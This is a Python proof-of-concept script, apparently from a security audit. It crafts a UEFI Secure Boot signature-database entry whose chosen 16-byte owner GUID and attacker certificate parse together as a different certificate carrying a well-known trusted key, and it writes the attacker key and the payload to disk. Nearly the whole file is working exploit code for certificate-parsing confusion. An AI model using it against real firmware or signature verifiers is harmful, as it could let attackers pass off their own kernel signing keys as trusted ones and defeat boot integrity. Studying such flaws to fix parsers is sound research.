"""Pre-existing question found while checking _cert_authority: can an EFI_SIGNATURE_DATA (owner GUID + certificate C)
parse, as a WHOLE, as another certificate whose key is a well-known one, while C itself is a complete, valid certificate
of the attacker's own key? The owner GUID is 16 bytes that whoever enrols the entry chooses.
Writes spoof/{C.der,payload.bin,attacker.key}."""
import datetime, sys, os
from cryptography import x509
from cryptography.x509.oid import NameOID, ObjectIdentifier
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa

OUT = "spoof"; os.makedirs(OUT, exist_ok=True)
WK = sys.argv[1]                                  # a well-known certificate (PEM) whose key the payload should show

def tlv(tag, body):
    n = len(body)
    if n < 128: ln = bytes([n])
    elif n < 256: ln = b"\x81" + bytes([n])
    else: ln = b"\x82" + n.to_bytes(2, "big")
    return bytes([tag]) + ln + body

def elements(der):
    """Top-level elements of a DER SEQUENCE body: list of raw TLVs."""
    out, i = [], 0
    while i < len(der):
        tag, l = der[i], der[i + 1]
        if l < 128: hl, n = 2, l
        else:
            k = l & 0x7f; hl, n = 2 + k, int.from_bytes(der[i + 2:i + 2 + k], "big")
        out.append(der[i:i + hl + n]); i += hl + n
    return out

def body(tlv_bytes):
    l = tlv_bytes[1]
    return tlv_bytes[2:] if l < 128 else tlv_bytes[2 + (l & 0x7f):]

wk = x509.load_pem_x509_certificate(open(WK, "rb").read())
wk_tbs = elements(body(elements(body(wk.public_bytes(serialization.Encoding.DER)))[0]))
# wk TBS: [version] serial sigalg issuer validity subject spki [extensions]
i = 1 if wk_tbs[0][0] == 0xA0 else 0
_, sigalg, issuer, validity, subject, spki = wk_tbs[i:i + 6]
SIG2 = sigalg
T_fixed = sigalg + issuer + validity + subject + spki + SIG2      # outer TBS tail (v1: no extensions) + outer sigalg

key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
open(f"{OUT}/attacker.key", "wb").write(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                                         serialization.NoEncryption()))
name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "Attacker kernel signing key")])
OID = ObjectIdentifier("1.3.6.1.4.1.55555.1")

def build(T):
    now = datetime.datetime(2025, 1, 1)
    b = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key())
         .serial_number(0x1234567).not_valid_before(now).not_valid_after(now + datetime.timedelta(days=3650))
         .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
         .add_extension(x509.UnrecognizedExtension(OID, T), critical=False))
    return b.sign(key, hashes.SHA256()).public_bytes(serialization.Encoding.DER)

# pass 1: find where T sits in C and how much of C follows it; the BIT STRING header (5 bytes) is the end of T
T0 = T_fixed + b"\x03\x82\x00\x00\x00"
C = build(T0); p = C.index(T0); rest = len(C) - (p + len(T0))
Lb = 1 + rest
T = T_fixed + b"\x03\x82" + Lb.to_bytes(2, "big") + b"\x00"
C = build(T); assert C.index(T) == p and len(C) - (p + len(T)) == rest
Ls = 4 + p
X = len(T_fixed) - len(SIG2)
Lt = 4 + Ls + X
Lo = 4 + Lt + len(SIG2) + 4 + Lb
guid = b"\x30\x82" + Lo.to_bytes(2, "big") + b"\x30\x82" + Lt.to_bytes(2, "big") + b"\x02\x82" + Ls.to_bytes(2, "big") + b"\x01\x02\x03\x04"
assert len(guid) == 16
payload = guid + C
assert 4 + Lo == len(payload), (4 + Lo, len(payload))
open(f"{OUT}/C.der", "wb").write(C)
open(f"{OUT}/payload.bin", "wb").write(payload)
print("C", len(C), "bytes; payload", len(payload), "bytes; owner GUID bytes", guid.hex())
